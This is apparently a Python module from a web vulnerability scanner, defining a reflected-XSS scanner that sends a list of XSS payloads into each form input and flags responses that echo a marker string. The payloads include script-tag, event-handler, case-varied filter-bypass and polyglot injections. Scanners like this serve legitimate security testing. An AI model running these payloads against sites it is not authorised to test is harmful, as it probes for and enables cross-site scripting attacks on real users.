import requests
from urllib.parse import quote
from google_toolkit.core.engine import BaseScanner

class XssScanner(BaseScanner):
    """Scans for reflected XSS vulnerabilities in forms."""

    def __init__(self, session):
        super().__init__(session)
        self.test_string = "gemini-xss-test-string-a5b3c2d1"
        self.payloads = [
            # Classic & HTML Injection
            f'"><h1 data-test="{self.test_string}">GEMINI</h1>',
            f'<script>var x="{self.test_string}";</script>',
            # Attribute Injection
            f'" autofocus onfocus=alert("{self.test_string}") ',
            f'" onmouseover=alert("{self.test_string}") ',
            # Bypass-style & Case Variations
            f'<iMg sRc=x oNeRrOr=alert("{self.test_string}")>',
            f'<dEtAiLs/oPeN/oNtOgGlE=alert("{self.test_string}")>',
            f'<sCrIpT>alert("{self.test_string}")</sCrIpT>',
            # Polyglot
            f'javascript:/*--></title></style></textarea></script></xmp><svg/onload=alert("{self.test_string}")>',
            # URL Encoded
            quote(f'<script>alert("{self.test_string}")</script>'),
            # With comments
            f'<!--><script>alert("{self.test_string}")</script>',
            f'<script>/*<!--*/alert("{self.test_string}")/*-->*/</script>',
        ]

    @property
    def name(self):
        return "Reflected XSS Scanner"

    @property
    def scanner_type(self):
        return 'form'

    def scan(self, forms):
        """Scans a list of forms for reflected XSS."""
        for form in forms:
            for input_field in form['inputs']:
                for payload in self.payloads:
                    data = {i['name']: 'test' for i in form['inputs']}
                    data[input_field['name']] = payload

                    try:
                        if form['method'] == 'post':
                            response = self.session.post(form['url'], data=data, timeout=10)
                        else:
                            response = self.session.get(form['url'], params=data, timeout=10)

                        if self.test_string in response.text:
                            yield {
                                "type": "Reflected XSS",
                                "url": form['url'],
                                "message": f"Potential XSS in input '{input_field['name']}' with payload: {payload}"
                            }
                            break 

                    except requests.exceptions.RequestException:
                        pass